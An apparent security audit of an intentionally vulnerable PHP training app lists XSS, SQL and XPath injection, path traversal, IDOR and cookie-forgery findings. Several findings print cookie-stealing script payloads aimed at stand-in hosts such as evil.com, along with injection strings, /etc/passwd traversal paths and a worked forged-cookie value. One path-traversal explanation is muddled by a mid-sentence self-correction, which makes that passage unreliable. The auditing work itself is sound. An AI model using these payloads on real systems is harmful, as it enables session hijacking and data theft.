
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
...
$this->htmlContent .= $string;
```
- **Explanation**: The values of `$_POST['user']` and `$_POST['resource']` (line 67-69) are attacker-controlled and are interpolated directly into an HTML string that is appended to the page content (`$this->htmlContent .= $string;`, line 87) without any HTML-encoding (e.g., `htmlspecialchars`). An attacker can submit a request with `user` or `resource` containing a payload such as `<script>document.location='http://evil.com/?c='+document.cookie</script>`, causing arbitrary JavaScript to execute in the browser of any user who views the lesson page (or is tricked into submitting the crafted POST). This enables session hijacking, credential theft, or defacement. The correct fix is to escape both values with `htmlspecialchars(..., ENT_QUOTES, 'UTF-8')` before embedding them in the HTML output.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization on Delete action (business layer access control bypass)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-285
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The Delete handler only checks that the target user differs from the logged-in user; it never verifies that the logged-in user has the `admin` role before calling `deleteUser()`. The UI hides the "Delete" button from employees/managers (screen 2), but the server accepts `action=Delete` from any authenticated session. An attacker logged in as a low-privileged employee can simply POST `action=Delete&user=<any id>` to delete managers and admins (including the admin account `John Wayne`), causing full data destruction and denial of the administrative function. The role is even fetched and then ignored — the code explicitly "rewards" the employee for the unauthorized deletion by marking the lesson complete.

### [HIGH] IDOR / broken access control on user profile view exposing PII and financial data
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89` and `202-243`
- **CWE**: CWE-639
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
```
```
private function showScreen3()
{
    $userDetails = $this->getUsers($_POST['user']);
    ...
    <th>Credit Card</th>
    <td>$userDetails[cc_no]</td>
    ...
    <th>Salary</th>
    <td>$userDetails[salary]</td>
```
- **Explanation**: `showScreen3()` renders the profile of whatever `user` id is supplied in the POST request, with no check that the requested id belongs to the logged-in user or that the logged-in user is authorized to view it. The employee UI only offers their own record in the dropdown, but tampering with the `user` parameter (e.g., POST `action=View&user=7`) lets any authenticated employee enumerate and view every other user's street address, city, phone number, salary, and full credit card number. This is a classic horizontally-escalated IDOR leading to disclosure of sensitive PII and payment data.

### [MEDIUM] Passwords stored and compared in plaintext
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265` (and schema at lines 300-322)
- **CWE**: CWE-256
- **Evidence**:
```
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
return (count($userResult) > 0 ? 1: 0);
```
- **Explanation**: Passwords are stored as cleartext in the database (`password varchar(50)` populated with values like `'larry'`, `'moe'`) and authentication is performed by direct plaintext comparison. Anyone who obtains a read on the database (e.g., via a SQL injection elsewhere in the application or a backup leak) immediately recovers every user's password, enabling account takeover across the application. Passwords should be stored as salted adaptive hashes (bcrypt/Argon2) and verified with a constant-time comparison function.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication on exception (authentication bypass)
- **File**: `challenges/single/FailOpenAuthentication/index.php:87-91`
- **CWE**: CWE-288
- **Evidence**:
```php
try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The session value is persisted *before* credentials are validated (`$this->saveSessionData(self::SESSION_NAME, $_POST['username'])` at line 76), and the session is only deleted inside the `else` branch. If any exception is thrown while evaluating the credential check (e.g., the `password` parameter is omitted entirely, triggering an undefined-index error that surfaces as an exception under the framework's error handling), execution jumps to the `catch` block: the session is **not** deleted and the lesson marks the user as authenticated (`setCompleted(true)`). An attacker simply submits `username=anything` with no `password` field (or otherwise forces an error during comparison) and is treated as logged in at line 99 without ever knowing the password. This is a classic fail-open error-handling flaw: the failure path grants access instead of denying it.

### [MEDIUM] Reflected/stored XSS via unescaped username in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: `$username` comes directly from `$_POST['username']` (stored in the lesson session at line 76) and is interpolated into HTML output without `htmlspecialchars()` or any output encoding. An attacker submits `username=<script>document.location='//evil/?c='+document.cookie</script>`; when the fail-open path (or any state where the session value survives) causes `showWelcomeMessage()` to render, the payload executes in the victim's browser, enabling session/cookie theft and defacement of the lesson page. The value is also persisted in session data, making it a stored XSS within the application's session scope.

### [LOW] Hardcoded plaintext credentials
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "webgoat";
const PASSWORD = "webgoat";
```
- **Explanation**: Valid credentials are hardcoded in source as plaintext constants. Anyone with read access to the codebase (e.g., via a source leak, public repository, or code disclosure) obtains valid login credentials, and the shared static password cannot be rotated without a code change. Credentials should be stored hashed (e.g., `password_hash()`/`password_verify()`) and loaded from configuration outside the code.

## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Forced browsing: unauthenticated access to sensitive configuration page
- **File**: `challenges/single/ForcedBrowsing/index.php:64-67`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The "configuration page" is served solely based on the requested URL matching `/conf`, with no authentication or authorization check of any kind. Any unauthenticated user who guesses or enumerates the hidden URL (e.g. `/conf`) gains access to a privileged admin function — in this lesson the page advertises the ability to reset the admin password. The resource is "protected" only by URL obscurity, which is the classic forced-browsing weakness: an attacker can discover the endpoint via directory brute-forcing, spidering, or leaked references and access it directly, bypassing the intended UI flow entirely. In a real application this pattern would expose admin functionality to anonymous users (broken access control); here it constitutes the intentionally vulnerable lesson content.

## challenges/single/ForgotPassword/index.php

### [LOW] Hardcoded credentials in source code
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```php
    const USERNAME = "admin";
    const FAV_COLOR = "green";
    const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The valid username, the answer to the "favorite color" recovery question, and the account password are hardcoded as class constants. Anyone with access to the source code (e.g., via a repository leak, backup exposure, or another file-disclosure bug) obtains the `admin` password directly, bypassing the authentication-recovery flow entirely. Secrets should never be embedded in source; they belong in protected configuration outside the codebase.

### [MEDIUM] Guessable secret answer with no rate limiting in password recovery
- **File**: `challenges/single/ForgotPassword/index.php:71-86`
- **CWE**: CWE-640 (also CWE-307)
- **Evidence**:
```php
        if (isset($_POST['submit'])) {

            if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
                // If the submission is correct
                $this->setCompleted(true);
```
- **Explanation**: The password-recovery mechanism grants the account password to anyone who supplies a username plus a "favorite color" answer drawn from a tiny guessable space (common colors). There is no rate limiting, lockout, CAPTCHA, or attempt counter (the hints themselves confirm "There is no lock out policy in place"), so an attacker can brute-force the answer offline of any detection: a script iterating over a few dozen color names per username recovers the password for any account using this scheme. Additionally, the recovered password is disclosed directly in the HTTP response rather than via a secure out-of-band reset flow, meaning an attacker who guesses the color gains full account takeover.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Session cookie set without HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u`, which holds a session-like value (`SESSION-123456678`), is set with the last `setcookie()` parameter (httponly) explicitly set to `false`. This makes the cookie readable by client-side JavaScript, so any XSS vulnerability in the application (or an injected script) can steal the session value via `document.cookie` and hijack the session. The lesson even demonstrates the fix at line 76 (`httponly` set to `true`), but the default state served to every visitor of this page leaves the cookie exposed. Additionally, the cookie is set without the `Secure` flag (secure parameter is `null`/false), so it would also be transmitted over plaintext HTTP, allowing interception on a network.

## challenges/single/HiddenFields/index.php

### [MEDIUM] Client-side price control allows parameter tampering (business logic bypass)
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-471 (Modification of Assumed-Immutable Data) / CWE-602 (Client-Side Enforcement of Server-Side Security)
- **Evidence**:
```php
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The unit price of the product is transmitted to the server from a hidden HTML form field and trusted without any server-side validation against a stored catalog price. An attacker can intercept the request (e.g., with a proxy) and set `price` to any value — including `0` or `1` — so the amount charged (`quantity * price`) is computed from attacker-controlled data. This is a classic e-commerce parameter tampering flaw: purchases can be made for an arbitrary (or zero) price, causing direct financial impact. The server must derive the price from server-side data (product catalog keyed by product ID) rather than from client input. (Note: this is the intentional lesson objective of this WebGoat-style challenge; in a production application it would be a real flaw.)

Note: the echo of `$amountCharged` at line 66 is **not** an XSS vector — PHP's multiplication operator coerces both operands to numbers, so the interpolated value is always numeric.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unescaped user input echoed into HTML
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST parameter is decoded and then concatenated directly into `$this->htmlContent` without any HTML-escaping (no `htmlspecialchars`/`htmlentities`). An attacker can submit `username=<script>document.location='https://evil.com/?c='+document.cookie</script>` (or, since `\n` is converted to `<br>`, any payload containing a newline is rendered as raw HTML). The injected script executes in the browser of any user who views the page, enabling cookie theft, session hijacking, or defacement. Even without a newline, the value at line 73 is still echoed unescaped, so the XSS works regardless of whether the "correct answer" branch is taken. The fix is to HTML-encode `$userName` before appending it to the output (e.g., `htmlspecialchars($userName, ENT_QUOTES)`), and render the intended line break via a safe encoding of the log-spoofing demonstration rather than raw `<br>` substitution of attacker-controlled data.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via unsanitized `$_POST['station']` concatenation
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: The user-controlled `$_POST['station']` value (passed as `$id` from line 106) is concatenated directly into the SQL query with no parameterization, casting, or escaping. An attacker can submit `101 OR 1 = 1` (as the lesson's own hints suggest) to dump all rows, or use stacked/subquery-based payloads (e.g., `101 UNION SELECT ...` depending on the `\jf::SQL` wrapper's multi-query support) to extract data from other tables in the database. Even though this is an intentionally vulnerable training lesson, the injection is fully reachable from an unauthenticated POST request and executes arbitrary SQL against the application database, which may contain other lessons' or the framework's data.

### [MEDIUM] Reflected XSS via unescaped `$_POST['station']` echoed into HTML
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw `$_POST['station']` value is interpolated directly into the HTML response without `htmlspecialchars()` or any output encoding. An attacker can craft a POST (or a page/link that auto-submits the form) with `station` containing e.g. `"><script>document.location='//evil.com/?c='+document.cookie</script>` to execute JavaScript in the victim's browser in the context of the application, enabling session/cookie theft or CSRF against the logged-in user.

### [LOW] Query results echoed into HTML without output encoding
- **File**: `challenges/single/NumericSQLInjection/index.php:109-116`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "
<tr>
    <td>$result[station]</td>
    <td>$result[name]</td>
    <td>$result[state]</td>
    ...
```
- **Explanation**: Database values returned by the injectable query (line 147) are rendered into the page without HTML encoding. Because the query itself is injectable, an attacker can control the returned rows (e.g., via `UNION SELECT`) and inject arbitrary HTML/JavaScript into the results table, producing stored-style/reflected XSS chained with the SQL injection.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal — Arbitrary File Read via unsanitized `$_POST['file']`
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly onto the allowed directory path with no validation, canonicalization, or `realpath()`/`basename()` check. An attacker can bypass the intended directory restriction by submitting `file=../../../../etc/passwd` (or any absolute path such as `file=/etc/shadow`, since `$allowedDir . "/etc/shadow"` — wait, absolute paths appended to a prefix still resolve, e.g. `$allowedDir . "/../../../etc/passwd"`), causing `file_get_contents()` to read and display arbitrary files readable by the web server user. This leaks sensitive content such as configuration files, credentials, or source code outside the allowed directory. The lesson's own completion check (`strpos($fileName, "/") != false`) confirms traversal is reachable, but it is never used as a security control — the file read happens regardless.

### [MEDIUM] Reflected XSS via unescaped `$_POST['file']` echoed into HTML
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The raw, user-controlled `$_POST['file']` value is interpolated into the HTML response without `htmlspecialchars()` (or any output encoding). An attacker can submit a POST request with `file=<script>document.location='https://evil.example/?c='+document.cookie</script>` (optionally combined with a nonexistent filename path so the alert branch is bypassed — the echo occurs inside the `file_exists()` success branch, so a payload ending in a valid relative path or using a payload like `<script>...</script>../x` that still resolves to an existing file, or simply targeting the `<option>` rendering path with a crafted value, works). The injected script executes in the victim's browser in the context of the application origin, enabling session cookie theft, defacement, or actions performed as the victim. The same unescaped interpolation pattern appears in the `<option value='$file'>$file</option>` loop (line 77), though there the values come from the directory listing rather than user input.

## challenges/single/SessionFixation/index.php

### [HIGH] Stored XSS via unescaped email content rendered in Stage 2
- **File**: `challenges/single/SessionFixation/index.php:148` (stored at line 79)
- **CWE**: CWE-79
- **Evidence**:
```
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
...
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
- **Explanation**: The raw `$_POST['content']` value is persisted in the session and later concatenated directly into the lesson's HTML output without any escaping (no `htmlspecialchars`/`htmlentities`). An attacker submits an email body containing `<script>document.location='http://evil/?c='+document.cookie</script>` as the "email content"; once the lesson advances to Stage 2, the payload is rendered and executed in the browser of anyone viewing that stage (the victim whose session stored it), allowing cookie/session theft or actions under the victim's session. The only validation on the input is `strpos(..., "?SID=")`, which does not sanitize anything.

### [MEDIUM] Reflected XSS / host-header injection into HTML href attribute
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-79
- **Evidence**:
```
$anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";
```
- **Explanation**: `$_SERVER['HTTP_HOST']` is attacker-controlled via the `Host` request header, and `$_SERVER['REQUEST_URI']` reflects the raw request path/query. Both are interpolated unescaped into an HTML attribute that is output to the page. A request with a `Host` header such as `evil'"><script>alert(1)</script>` or a crafted `REQUEST_URI` (e.g. `?x='><img src=x onerror=alert(1)>`) breaks out of the `href` attribute and executes script in the victim's browser. Additionally, controlling `Host` lets an attacker rewrite the lesson's links to point at an attacker-controlled origin (link injection/phishing).

### [LOW] Hardcoded credentials in source code
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Authentication credentials are hardcoded as class constants and compared directly against user-supplied values. Anyone with access to the source (or the published hints, which literally disclose the password at line 67) can authenticate as the "Jane" account. In this training application the impact is limited, but the pattern of plaintext, source-embedded credentials is a concrete security weakness if reused outside the lesson context.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Forgeable authentication cookie using trivially reversible encoding and hardcoded salt
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72` (and verification logic at lines 89–99, encoding at lines 131–138)
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```
const SALT = "12345";
...
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
...
} elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME3.self::SALT)) {
    // If the cookie is correctly guessed
    $this->showWelcomeMessage(self::USERNAME3);
    $this->setCompleted(true);
}
...
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
- **Explanation**: The authentication token is not a cryptographically signed or random value — it is simply `username + "12345"` with each character incremented by one and the string reversed. The "salt" is hardcoded in the source and the transformation is fully reversible without any secret. An attacker who knows (or brute-forces) a username can compute the valid cookie offline — e.g., for `alice`: `alice12345` → shift each char +1 → `bmbef23456` → reverse → `65432efbmb` — and set `AuthCookie=65432efbmb` in their browser to authenticate as `alice` (line 95–98 grants access and marks the lesson complete) without ever knowing a password. This is a complete authentication bypass for any account whose username is guessable.

### [HIGH] Hardcoded credentials with username equal to password
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-34` (used at lines 71, 74)
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
...
if ($_POST['username'] == self::USERNAME1 && $_POST['password'] == self::USERNAME1) {
...
} elseif ($_POST['username'] == self::USERNAME2 && $_POST['password'] == self::USERNAME2) {
```
- **Explanation**: Valid credentials are hardcoded in source code, and the password for each account is identical to the username (`webgoat`/`webgoat`, `owasp`/`owasp`). Anyone with access to the source (or the public WebGoat documentation) can log in immediately, and trivially guessable passwords make the accounts vulnerable to brute force. Account `alice` has no login path at all — she exists solely as a cookie-forgery target, confirming the intended bypass.

### [MEDIUM] Authentication cookie set without HttpOnly/Secure flags and no session binding
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72` (also lines 75, 84)
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
```
- **Explanation**: `setcookie()` is called without the `HttpOnly`, `Secure`, or `SameSite` attributes, so the authentication cookie defaults to accessible from JavaScript (`HttpOnly=false`) and is sent over plain HTTP. Any XSS in the application (or a network MITM) can read/steal the auth cookie and replay it to impersonate the user. The token is also static and never rotated or bound to a session, so a stolen cookie grants permanent access.

### [LOW] Logout state change via POST form with no CSRF protection
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:83-86`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```
if (isset($_POST['logout'])) {
    setcookie(self::AUTH_COOKIE, "", time() - 3600);
    unset($_COOKIE[self::AUTH_COOKIE]);
}
```
- **Explanation**: The logout action is triggered by an unauthenticated POST with no CSRF token (see the form generated at line 120). An attacker can force a victim to log out by submitting a cross-site form to this endpoint (a logout-CSRF). Impact is limited to a denial-of-service on the user's session, hence LOW severity.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in login query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied `$_POST['username']` and `$_POST['pass']` are interpolated directly into the XPath expression without any escaping or parameterization. An attacker can break out of the string literal and inject arbitrary XPath logic. For example, submitting `username = ' or '1'='1` (or `' or 1=1 or '`) makes the predicate evaluate to true for every node, returning all employee records. This bypasses the authentication check entirely and leaks sensitive data (login IDs, account numbers, salaries) of every employee in `employees.xml`, which are then rendered directly into the response (lines 81–88). Since the lesson marks completion when more than one record is returned, the injection also trivially satisfies the challenge condition, but in a real deployment the same pattern would constitute a full authentication bypass and data disclosure. The injected values should be escaped/parameterized (e.g., using `XSLTParameter`-style binding or quoting/escaping user input) before being embedded in the XPath query.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unvalidated `pin` parameter echoed into HTML
- **File**: `challenges/single/XSS1/index.php:70-72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `$_POST['pin']` value is interpolated directly into an HTML string without any output encoding (`htmlspecialchars`, etc.). Because the validation `!is_numeric($pin) || (strlen($pin) != 3)` fails for any non-numeric input, an attacker can force the error branch with a payload such as `pin=<script>fetch('http://evil/?c='+document.cookie)</script>`; the payload is then reflected verbatim into the rendered page and executed in the victim's browser. The lesson's own hints confirm the intended impact: stealing the `JSESSIONID` cookie (session hijacking) and accessing sensitive form fields such as the credit card number. Any user who can be tricked into submitting a crafted request (e.g., via a forged auto-submitting form or link to the page) has their session and page data exposed to the attacker.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS) via unsanitized message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
...
foreach ($allMessages as $message) {
    $this->htmlContent .= "<li>$message[message]</li>";
}
```
- **Explanation**: User-supplied input from `$_POST['message']` is stored in the database (`addMessage()`, line 111) without any sanitization or validation, and is later rendered directly into the HTML page at line 78 with no output encoding (`htmlspecialchars`, etc.). An attacker can submit a payload such as `<script>document.location='http://evil.com/?c='+document.cookie</script>` as a message; the script is then persisted and executed in the browser of every user who views the lesson page. Since the payload is stored server-side, this is a stored (Type-2) XSS: it can be used to hijack sessions, steal credentials/cookies, deface the page, or deliver exploits to other users (including any admin who visits), without requiring the victim to click a crafted link.

Note: the SQL statements themselves (lines 94, 102–103, 111, 116) use parameterized queries or constant table names, so they are not injectable — the XSS above is the concrete exploitable weakness in this file. (This appears to be an intentionally vulnerable training lesson; if deployed outside a sandboxed training environment, the finding stands as a real vulnerability.)

## challenges/single/XSS3/index.php

### [HIGH] Reflected/Cross-Site Scripting via unsanitized POST input
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```
        if (isset($_POST['submit'])) {
            $this->addMessage($_POST['message']);
        }
```
- **Explanation**: The user-controlled `$_POST['message']` value is passed directly to `addMessage()` without any sanitization, validation, or output encoding. The lesson's own hints ("`&lt;script&gt;` will not work as the page is already loaded") confirm the message content is rendered into the page DOM, meaning attacker-supplied HTML/JavaScript is injected into the rendered page. An attacker can submit a payload such as `<img src=x onerror=alert(document.cookie)>` or `<script>...</script>` as `message`, which is then executed in the browser of any user viewing the lesson page (stored/reflected XSS depending on how messages are persisted by the base class). Impact includes session hijacking, cookie theft, and arbitrary client-side actions in the victim's session context. The correct fix is to HTML-encode the message (e.g., `htmlspecialchars($input, ENT_QUOTES, 'UTF-8')`) before rendering it.
